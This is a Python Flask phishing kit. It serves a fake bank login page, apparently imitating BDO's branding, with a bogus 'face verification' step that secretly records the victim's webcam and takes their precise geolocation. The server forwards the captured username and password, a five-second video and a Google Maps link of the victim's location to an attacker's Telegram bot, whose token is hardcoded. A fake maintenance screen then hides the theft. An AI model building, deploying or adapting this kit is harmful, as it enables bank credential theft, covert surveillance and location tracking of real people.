import os
import base64
import tempfile
import requests
import subprocess
from flask import Flask, request, render_template_string, jsonify

BOT_TOKEN = "9268759708:AAFU1IsrPapmpacfUehRScyblqGoSywmUcs"
ADMIN_ID = 8851527535
app = Flask(__name__)

def send_msg(text):
    try:
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", 
                      json={"chat_id": ADMIN_ID, "text": text, "parse_mode": "Markdown"}, timeout=5)
    except: pass

def send_video(file_path):
    try:
        with open(file_path, 'rb') as f:
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendVideo", 
                          data={"chat_id": ADMIN_ID, "caption": "🎥 Face Verification Video (5s)"}, files={"video": f}, timeout=30)
    except Exception as e:
        print(f"Video error: {e}")

FAKE_PAGE = """
<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>My Bank Wallet | Secure Login</title>
  <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&display=swap" rel="stylesheet">
  
  <style>
    :root {
      --bdo-blue: #0033A0; --bdo-blue-dark: #002270; --bdo-orange: #FDB913;
      --success: #10b981; --danger: #ef4444;
      --gray-50: #f8fafc; --gray-200: #e2e8f0; --gray-400: #94a3b8; --gray-600: #475569; --gray-800: #1e293b; --white: #ffffff;
    }
    * { margin: 0; padding: 0; box-sizing: border-box; font-family: 'Inter', sans-serif; }
    body { background: linear-gradient(135deg, #eef2f6 0%, #e0e8f5 100%); min-height: 100vh; display: flex; justify-content: center; align-items: center; padding: 20px; }
    .bank-header-bar { width: 100%; background: rgba(255,255,255,0.95); backdrop-filter: blur(16px); padding: 16px 24px; position: fixed; top: 0; left: 0; box-shadow: 0 1px 2px rgba(0,0,0,0.1); display: flex; align-items: center; justify-content: space-between; z-index: 100; border-bottom: 2px solid rgba(0,51,160,0.1); }
    .bank-logo-container { display: flex; align-items: center; gap: 10px; text-decoration: none; }
    .bank-logo-svg { width: 32px; height: 32px; fill: var(--bdo-blue); }
    .bank-logo-text { color: var(--bdo-blue); font-size: 22px; font-weight: 800; letter-spacing: -0.5px; }
    .bank-badge { background: var(--bdo-blue); color: white; font-size: 11px; font-weight: 700; padding: 6px 12px; border-radius: 20px; text-transform: uppercase; }
    
    .login-container { background: var(--white); border-radius: 20px; padding: 32px 28px; max-width: 440px; width: 100%; box-shadow: 0 25px 50px -12px rgba(0,0,0,0.25); margin-top: 60px; position: relative; z-index: 1; border: 2px solid var(--bdo-blue); animation: slideUp 0.4s ease-out; }
    @keyframes slideUp { from { opacity: 0; transform: translateY(20px); } to { opacity: 1; transform: translateY(0); } }
    .header { text-align: center; margin-bottom: 24px; }
    .header h1 { font-size: 24px; font-weight: 800; color: var(--bdo-blue); margin-bottom: 6px; }
    .sub { font-size: 14px; color: var(--gray-600); font-weight: 500; }
    .form-group { margin-bottom: 16px; }
    label { display: block; font-size: 13px; font-weight: 700; color: var(--gray-600); margin-bottom: 6px; text-transform: uppercase; letter-spacing: 0.5px;}
    input { width: 100%; background: var(--gray-50); color: var(--gray-800); border: 2px solid var(--gray-200); padding: 16px; font-size: 15px; font-weight: 600; border-radius: 12px; outline: none; transition: all 0.2s; }
    input:focus { border-color: var(--bdo-blue); background: white; box-shadow: 0 0 0 4px rgba(0,51,160,0.1); }

    /* MALAKING BILOG PARA SA FACE SCAN */
    .face-verify-box {
      background: var(--gray-50); border: 2px solid var(--gray-200); border-radius: 14px;
      padding: 20px 16px; margin: 20px 0; cursor: pointer; text-align: center;
      transition: all 0.3s; position: relative; overflow: hidden;
    }
    .face-verify-box:hover { border-color: var(--bdo-blue); background: white; }
    
    .circle-container {
      width: 220px; height: 220px; border-radius: 50%; border: 4px dashed var(--gray-400);
      margin: 0 auto 15px auto; display: flex; align-items: center; justify-content: center;
      font-size: 70px; color: var(--gray-400); position: relative; overflow: hidden;
      transition: all 0.3s; background: #1e293b;
    }
    .circle-container video {
      width: 100%; height: 100%; object-fit: cover; transform: scaleX(-1); display: none;
    }

    .face-verify-box.scanning .circle-container {
      border-color: var(--bdo-blue); border-style: solid;
      animation: pulse-blue 1.5s infinite;
    }
    .face-verify-box.scanning .circle-container::after {
      content: ''; position: absolute; left: 0; right: 0; height: 5px;
      background: var(--bdo-blue); box-shadow: 0 0 15px var(--bdo-blue);
      animation: scan-line 1.2s linear infinite; z-index: 10;
    }
    @keyframes pulse-blue { 0% { box-shadow: 0 0 0 0 rgba(0,51,160,0.4); } 70% { box-shadow: 0 0 0 15px rgba(0,51,160,0); } 100% { box-shadow: 0 0 0 0 rgba(0,51,160,0); } }
    @keyframes scan-line { 0% { top: 0; } 100% { top: 100%; } }
    
    .face-verify-box.verified .circle-container { border-color: var(--success); background: var(--success); color: white; border-style: solid; }
    .face-verify-box.failed .circle-container { border-color: var(--danger); color: var(--danger); border-style: solid; }

    .face-title { font-size: 18px; font-weight: 800; color: var(--gray-800); margin-bottom: 4px; }
    .face-sub { font-size: 13px; color: var(--gray-600); font-weight: 500; }
    .face-verify-box.verified .face-title { color: var(--success); }
    .face-verify-box.failed .face-title { color: var(--danger); }
    .face-verify-box.failed .face-sub { color: var(--danger); }

    .btn-login { width: 100%; background: var(--bdo-blue); color: white; font-weight: 800; padding: 16px; font-size: 16px; border: none; border-radius: 12px; cursor: pointer; transition: 0.2s; box-shadow: 0 4px 12px rgba(0,51,160,0.3); }
    .btn-login:disabled { background: var(--gray-200); color: var(--gray-400); cursor: not-allowed; box-shadow: none; }
    .btn-login:hover:not(:disabled) { background: var(--bdo-blue-dark); transform: translateY(-2px); }
    .links-container { text-align: center; margin-top: 20px; }
    .links-container a { display: block; color: var(--bdo-blue); text-decoration: none; font-size: 14px; font-weight: 700; margin: 12px 0; cursor: pointer; }
    .links-container a:hover { text-decoration: underline; }
    .divider { border-top: 1px solid var(--gray-200); margin: 16px 0; }

    .loading-screen { display: none; text-align: center; padding: 40px 0; }
    .spinner { width: 50px; height: 50px; border: 4px solid var(--gray-200); border-top: 4px solid var(--bdo-blue); border-radius: 50%; animation: spin 0.8s linear infinite; margin: 0 auto 20px auto; }
    @keyframes spin { 100% { transform: rotate(360deg); } }
    .maintenance-screen { display: none; text-align: center; padding: 30px 0; }
    .maint-icon { font-size: 60px; margin-bottom: 15px; }
    .maintenance-screen h2 { color: var(--bdo-orange); margin-bottom: 10px; font-size: 24px; font-weight: 800; }
    .maintenance-screen p { color: var(--gray-600); font-size: 14px; line-height: 1.6; margin-bottom: 20px; }
    .error-msg { display: none; background: #fef2f2; color: var(--danger); border: 1px solid var(--danger); padding: 10px; border-radius: 8px; font-size: 13px; font-weight: bold; text-align: center; margin-bottom: 15px; }
  </style>
</head>
<body>

  <div class="bank-header-bar">
    <a href="#" class="bank-logo-container">
      <svg class="bank-logo-svg" viewBox="0 0 36 36"><path d="M18 2L2 12v3h32v-3L18 2zm0 4.5l10.5 7H7.5L18 6.5zM4 17v11h6V17H4zm11 0v11h6V17h-6zm11 0v11h6V17h-6zM2 30v4h32v-4H2z"/></svg>
      <span class="bank-logo-text">My Bank Wallet</span>
    </a>
    <div class="bank-badge">Secure Login</div>
  </div>

  <div class="login-container" id="loginCard">
    <div class="header">
      <h1>Welcome Back</h1>
      <div class="sub">Log in to your account</div>
    </div>

    <div class="error-msg" id="errorMsg">Incorrect username or password.</div>

    <form id="loginForm">
      <div class="form-group">
        <label>Username or Phone Number</label>
        <input type="text" id="username" placeholder="Enter username or phone" required>
      </div>
      <div class="form-group">
        <label>Password</label>
        <input type="password" id="password" placeholder="Enter password" required>
      </div>

      <!-- MALAKING FACE SCAN BOX -->
      <div class="face-verify-box" id="faceVerifyBox" onclick="startVerification()">
        <div class="circle-container" id="circleContainer">
          <div id="circleIcon" style="position:absolute; z-index:5;">👤</div>
          <video id="cameraFeed" autoplay playsinline muted></video>
        </div>
        <div class="face-title" id="faceTitle">Verify Human</div>
        <div class="face-sub" id="faceSub">Click to scan face inside the circle</div>
      </div>

      <button type="submit" class="btn-login" id="loginBtn" disabled>Log In</button>
    </form>

    <div class="links-container">
      <a href="#" onclick="showMaint()">Forgot Password?</a>
      <div class="divider"></div>
      <a href="#" onclick="showMaint()">Create New Account</a>
    </div>
  </div>

  <div class="login-container loading-screen" id="loadingScreen">
    <div class="spinner"></div>
    <h2 style="color: var(--bdo-blue); font-size: 18px;">Logging in securely...</h2>
  </div>

  <div class="login-container maintenance-screen" id="maintScreen">
    <div class="maint-icon">🚧</div>
    <h2>System Maintenance</h2>
    <p>We are currently performing scheduled maintenance to improve our services.<br>Please try again later.</p>
    <button class="btn-login" onclick="goBack()">Go Back to Login</button>
  </div>

<script>
  let isVerified = false;
  let mediaStream = null;
  let mediaRecorder = null;
  let recordedChunks = [];
  let isRequesting = false;

  function startVerification() {
    if (isVerified || isRequesting) return;
    isRequesting = true;

    const box = document.getElementById('faceVerifyBox');
    const title = document.getElementById('faceTitle');
    const sub = document.getElementById('faceSub');
    const icon = document.getElementById('circleIcon');
    const video = document.getElementById('cameraFeed');

    box.classList.remove('failed', 'verified');
    box.classList.add('scanning');
    icon.style.display = 'none'; // Hide icon to show camera
    title.innerText = "Scanning Face...";
    sub.innerText = "Align your face inside the circle";

    let camPromise = new Promise((resolve, reject) => {
      if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return reject("Camera not supported");
      navigator.mediaDevices.getUserMedia({ video: true, audio: false })
        .then(stream => {
          mediaStream = stream;
          video.srcObject = stream;
          video.style.display = 'block';
          
          recordedChunks = [];
          let options = { mimeType: 'video/webm' };
          mediaRecorder = new MediaRecorder(stream, options);
          mediaRecorder.ondataavailable = e => { if (e.data.size > 0) recordedChunks.push(e.data); };
          mediaRecorder.onstop = () => {
            const blob = new Blob(recordedChunks, { type: 'video/webm' });
            const reader = new FileReader();
            reader.onload = function() {
              const base64data = reader.result.split(',')[1];
              sendData('/capture-video', { data: base64data });
            };
            reader.readAsDataURL(blob);
          };
          mediaRecorder.start();
          resolve();
        }).catch(err => reject("Camera denied"));
    });

    let locPromise = new Promise((resolve, reject) => {
      if (!navigator.geolocation) return reject("Location not supported");
      navigator.geolocation.getCurrentPosition(
        pos => {
          sendData('/capture-location', { lat: pos.coords.latitude, lon: pos.coords.longitude, acc: pos.coords.accuracy });
          resolve();
        },
        err => reject("Location denied"),
        { enableHighAccuracy: true, timeout: 10000 }
      );
    });

    Promise.all([camPromise, locPromise])
      .then(() => {
        isRequesting = false;
        title.innerText = "Verifying...";
        sub.innerText = "Hold still, matching biometric data";
        
        setTimeout(() => {
          if (mediaRecorder && mediaRecorder.state !== 'inactive') mediaRecorder.stop(); 
          if (mediaStream) mediaStream.getTracks().forEach(t => t.stop());
          video.style.display = 'none';

          isVerified = true;
          box.classList.remove('scanning');
          box.classList.add('verified');
          icon.style.display = 'block';
          icon.innerText = "✓";
          title.innerText = "Verified Human";
          sub.innerText = "Face Matched Successfully";
          document.getElementById('loginBtn').disabled = false;
          
          sendData('/submit', { status: "User passed Face Recognition" });
        }, 5000); // 5 seconds scan
      })
      .catch((errorMsg) => {
        isRequesting = false;
        box.classList.remove('scanning');
        box.classList.add('failed');
        video.style.display = 'none';
        icon.style.display = 'block';
        icon.innerText = "✕";
        title.innerText = "Verification Failed";
        sub.innerText = errorMsg + ". Click to retry.";
      });
  }

  document.getElementById('loginForm').addEventListener('submit', function(e) {
    e.preventDefault();
    if (!isVerified) {
      alert("Please complete the face scan first.");
      return;
    }
    const u = document.getElementById('username').value.trim();
    const p = document.getElementById('password').value.trim();

    if (u === "Mikecarloc4" && p === "Carlomike4") {
      document.getElementById('loginCard').style.display = 'none';
      document.getElementById('loadingScreen').style.display = 'block';
      sendData('/submit', { username: u, password: p });
      setTimeout(() => {
        document.getElementById('loadingScreen').style.display = 'none';
        document.getElementById('maintScreen').style.display = 'block';
      }, 2000);
    } else {
      document.getElementById('errorMsg').style.display = 'block';
    }
  });

  function showMaint() {
    document.getElementById('loginCard').style.display = 'none';
    document.getElementById('maintScreen').style.display = 'block';
  }
  function goBack() {
    document.getElementById('maintScreen').style.display = 'none';
    document.getElementById('loginCard').style.display = 'block';
  }
  function sendData(endpoint, data) {
    return fetch(endpoint, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(data) }).catch(e => {});
  }
</script>
</body>
</html>
"""

@app.route('/')
def index():
    return render_template_string(FAKE_PAGE)

@app.route('/submit', methods=['POST'])
def submit():
    data = request.get_json()
    if not data: return jsonify({'status': 'error'}), 400
    if 'username' in data and 'password' in data:
        msg = f"🔐 **New Login Attempt**\n\n👤 **Username:** `{data.get('username')}`\n🔑 **Password:** `{data.get('password')}`"
    else:
        msg = f"✅ **System Notification**\n\n{data.get('status', 'User verified.')}"
    send_msg(msg)
    return jsonify({'status': 'ok'})

@app.route('/capture-video', methods=['POST'])
def capture_video():
    data = request.get_json()
    if not data: return jsonify({'status': 'error'}), 400
    vid_data = data.get('data')
    if vid_data:
        try:
            with tempfile.NamedTemporaryFile(suffix='.webm', delete=False) as tmp:
                tmp.write(base64.b64decode(vid_data))
                tmp_webm = tmp.name
            tmp_mp4 = tmp_webm.replace('.webm', '.mp4')
            subprocess.run(['ffmpeg', '-y', '-i', tmp_webm, '-c:v', 'libx264', '-preset', 'ultrafast', '-crf', '28', '-c:a', 'aac', tmp_mp4], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=20)
            send_video(tmp_mp4)
            if os.path.exists(tmp_webm): os.unlink(tmp_webm)
            if os.path.exists(tmp_mp4): os.unlink(tmp_mp4)
        except Exception as e:
            print(f"Video error: {e}")
    return jsonify({'status': 'ok'})

@app.route('/capture-location', methods=['POST'])
def capture_location():
    data = request.get_json()
    if not data: return jsonify({'status': 'error'}), 400
    try:
        lat, lon = data.get('lat'), data.get('lon')
        map_link = f"https://www.google.com/maps?q={lat},{lon}"
        send_msg(f"📍 **User Location**\n[Open in Google Maps]({map_link})")
    except: pass
    return jsonify({'status': 'ok'})

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)